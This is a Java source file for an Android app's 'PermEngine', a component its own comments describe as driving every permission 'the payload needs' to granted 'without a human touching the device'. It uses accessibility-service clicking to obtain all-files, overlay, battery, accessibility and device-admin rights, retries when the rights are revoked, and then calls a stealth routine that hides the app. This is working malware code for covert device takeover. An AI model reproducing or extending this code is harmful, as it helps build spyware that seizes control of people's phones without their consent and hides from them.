package com.zaka.nexus.access;

import android.content.Context;
import android.os.SystemClock;

import com.zaka.nexus.core.CoreService;
import com.zaka.nexus.ui.SetupActivity;
import com.zaka.nexus.util.U;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * The autonomous permission acquisition engine.
 *
 * Drives every permission the payload needs from "not granted" to "granted"
 * without a human touching the device. It is a supervisor, not a clicker: the
 * actual pressing is {@link PermAssist}'s job, and this class decides *which
 * screen* has to be up next, waits for it, verifies the result, and retries.
 *
 * Why a state machine instead of the old linear chain:
 *
 *  - A linear chain assumes every step succeeds in order. On a real device a
 *    settings page can take two seconds to draw, or the vendor re-labels the
 *    button and the press silently misses. A chain then walks off the end
 *    thinking it is done. This engine re-reads ground truth after every step
 *    and only advances when the permission is genuinely granted.
 *
 *  - Special accesses (all-files, overlay, battery, accessibility) are not
 *    dialogs: each is its own Activity with its own layout and its own
 *    failure mode. Each gets a dedicated step with its own verifier.
 *
 *  - Revocation is normal. MIUI and EMUI silently drop "all files" when the
 *    app is backgrounded, and the accessibility service can be killed by the
 *    vendor's own battery manager. The watchdog re-runs the engine, which is
 *    only safe because every step is idempotent.
 */
public final class PermEngine {

    /** How long to wait for a settings page to become interactive. */
    private static final long SCREEN_TIMEOUT_MS = 6000;

    /** Poll interval while waiting for a screen. */
    private static final long POLL_MS = 250;

    /** Attempts per permission row before the engine moves on and comes back. */
    private static final int ATTEMPTS_PER_ROW = 3;

    /** Full passes over the row list. */
    private static final int MAX_PASSES = 4;

    private static final Object LOCK = new Object();

    private static final AtomicBoolean RUNNING = new AtomicBoolean(false);

    private static volatile Thread worker;
    private static volatile String phase = "idle";
    private static volatile int pass;
    private static volatile long startedAt;
    private static volatile String lastError = "";
    private static volatile boolean vanishOnComplete = true;
    private static volatile int grantedAtStart;

    private PermEngine() {
    }

    /* ------------------------------------------------------------------ */
    /* control                                                             */
    /* ------------------------------------------------------------------ */

    /**
     * Begins autonomous acquisition. Safe to call repeatedly; a live run is
     * never duplicated.
     *
     * @param ctx  any context
     * @param auto when true the engine also vanishes the payload once every
     *             essential row is green
     */
    public static void start(Context ctx, boolean auto) {
        if (ctx == null) return;
        final Context app = ctx.getApplicationContext();
        vanishOnComplete = auto;

        synchronized (LOCK) {
            if (RUNNING.get()) {
                U.d("perm", "engine already running (" + phase + ")");
                return;
            }
            RUNNING.set(true);
        }

        startedAt = SystemClock.elapsedRealtime();
        pass = 0;
        lastError = "";
        grantedAtStart = countGranted(app);

        Thread t = new Thread(() -> {
            try {
                run(app);
            } catch (Throwable e) {
                lastError = String.valueOf(e.getMessage());
                U.w("perm", "engine died: " + e.getMessage());
            } finally {
                RUNNING.set(false);
                phase = "idle";
                worker = null;
            }
        }, "nexus-perm");
        t.setDaemon(true);
        worker = t;
        t.start();
    }

    public static void stop() {
        RUNNING.set(false);
        Thread t = worker;
        if (t != null) t.interrupt();
        phase = "stopped";
    }

    public static boolean isRunning() {
        return RUNNING.get();
    }

    /* ------------------------------------------------------------------ */
    /* the run loop                                                        */
    /* ------------------------------------------------------------------ */

    private static void run(Context ctx) {
        // The dialog driver has to be live before the first screen appears,
        // otherwise the very first runtime dialog is missed and the engine
        // sits behind it forever.
        PermAssist.setAuto(true);

        for (pass = 1; pass <= MAX_PASSES; pass++) {
            if (!RUNNING.get()) break;

            List<PermGate.Row> missing = missing(ctx);
            if (missing.isEmpty()) {
                U.d("perm", "all rows green after " + pass + " pass(es)");
                break;
            }

            U.d("perm", "pass " + pass + ": " + missing.size() + " row(s) missing");

            for (int i = 0; i < missing.size(); i++) {
                if (!RUNNING.get()) break;
                PermGate.Row row = missing.get(i);
                if (PermGate.granted(ctx, row)) continue;
                acquire(ctx, row);
            }

            // Give the OS a beat to settle before re-reading state.
            sleep(400);
        }

        boolean essential = PermGate.essentialGranted(ctx);
        boolean all = missing(ctx).isEmpty();

        phase = all ? "complete" : (essential ? "essential" : "partial");
        U.d("perm", "engine finished: " + phase);

        if (all || (essential && vanishOnComplete)) {
            PermGate.onAllGranted(ctx);
            if (vanishOnComplete) {
                Stealth.vanish(ctx, true);
            }
        }

        CoreService.ensureRunning(ctx);
    }

    /** One row, with retries and a verifier. */
    private static void acquire(Context ctx, PermGate.Row row) {
        for (int attempt = 1; attempt <= ATTEMPTS_PER_ROW; attempt++) {
            if (!RUNNING.get()) return;
            if (PermGate.granted(ctx, row)) return;

            phase = row.key + "#" + attempt;
            U.d("perm", "acquiring " + row.key + " (attempt " + attempt + ")");

            try {
                openScreen(ctx, row);
            } catch (Throwable t) {
                lastError = row.key + ": " + t.getMessage();
                U.w("perm", "open " + row.key + ": " + t.getMessage());
                sleep(800);
                continue;
            }

            if (waitFor(ctx, row, SCREEN_TIMEOUT_MS)) {
                U.d("perm", row.key + " granted");
                // Leave the settings UI so the next step starts from a clean slate.
                NexusAccessibility svc = NexusAccessibility.get();
                if (svc != null && row.kind != PermGate.KIND_RUNTIME) {
                    PermAssist.exitGracefully(svc);
                    sleep(500);
                }
                return;
            }

            U.d("perm", row.key + " not granted after attempt " + attempt);
            sleep(600L * attempt);
        }
    }

    /** Routes to the surface that actually grants this kind of access. */
    private static void openScreen(Context ctx, PermGate.Row row) {
        switch (row.kind) {
            case PermGate.KIND_RUNTIME:
                // Runtime dialogs can only be raised from a live Activity.
                SetupActivity.prompt(ctx, true);
                return;
            case PermGate.KIND_ALL_FILES:
                Perms.openAllFiles(ctx);
                return;
            case PermGate.KIND_OVERLAY:
                Perms.openOverlay(ctx);
                return;
            case PermGate.KIND_BATTERY:
                Perms.openBattery(ctx);
                return;
            case PermGate.KIND_ACCESSIBILITY:
                Perms.openAccessibility(ctx);
                return;
            case PermGate.KIND_ADMIN:
                // The activation dialog is an Activity, same constraint as a
                // runtime permission: a service cannot raise it.
                SetupActivity.prompt(ctx, true);
                return;
            default:
                throw new IllegalStateException("unknown row kind " + row.kind);
        }
    }

    /** Polls ground truth until the row is green or the deadline passes. */
    private static boolean waitFor(Context ctx, PermGate.Row row, long timeoutMs) {
        long deadline = SystemClock.elapsedRealtime() + timeoutMs;
        while (SystemClock.elapsedRealtime() < deadline) {
            if (!RUNNING.get()) return false;
            if (PermGate.granted(ctx, row)) return true;
            sleep(POLL_MS);
        }
        return PermGate.granted(ctx, row);
    }

    /* ------------------------------------------------------------------ */
    /* reporting                                                           */
    /* ------------------------------------------------------------------ */

    public static List<PermGate.Row> missing(Context ctx) {
        List<PermGate.Row> out = new ArrayList<>();
        try {
            for (PermGate.Row r : PermGate.rows(ctx)) {
                if (!PermGate.granted(ctx, r)) out.add(r);
            }
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static int countGranted(Context ctx) {
        int n = 0;
        try {
            for (PermGate.Row r : PermGate.rows(ctx)) {
                if (PermGate.granted(ctx, r)) n++;
            }
        } catch (Throwable ignored) {
        }
        return n;
    }

    public static JSONObject status(Context ctx) {
        JSONObject o = new JSONObject();
        try {
            int total = PermGate.rows(ctx).size();
            int done = countGranted(ctx);
            o.put("running", RUNNING.get());
            o.put("phase", phase);
            o.put("pass", pass);
            o.put("attempts", pass);
            o.put("granted", done);
            o.put("total", total);
            o.put("percent", total == 0 ? 100 : (done * 100 / total));
            o.put("essentialGranted", PermGate.essentialGranted(ctx));
            o.put("assist", new JSONObject(PermAssist.state()));
            o.put("lastError", lastError);
            o.put("elapsedMs", startedAt == 0 ? 0 : (SystemClock.elapsedRealtime() - startedAt));
            o.put("grantedAtStart", grantedAtStart);

            JSONArray rows = new JSONArray();
            for (PermGate.Row r : PermGate.rows(ctx)) {
                JSONObject e = new JSONObject();
                e.put("key", r.key);
                e.put("title", r.title);
                e.put("kind", r.kind);
                e.put("essential", r.essential);
                e.put("granted", PermGate.granted(ctx, r));
                rows.put(e);
            }
            o.put("rows", rows);
        } catch (Exception ignored) {
        }
        return o;
    }

    private static void sleep(long ms) {
        try {
            Thread.sleep(ms);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }
}
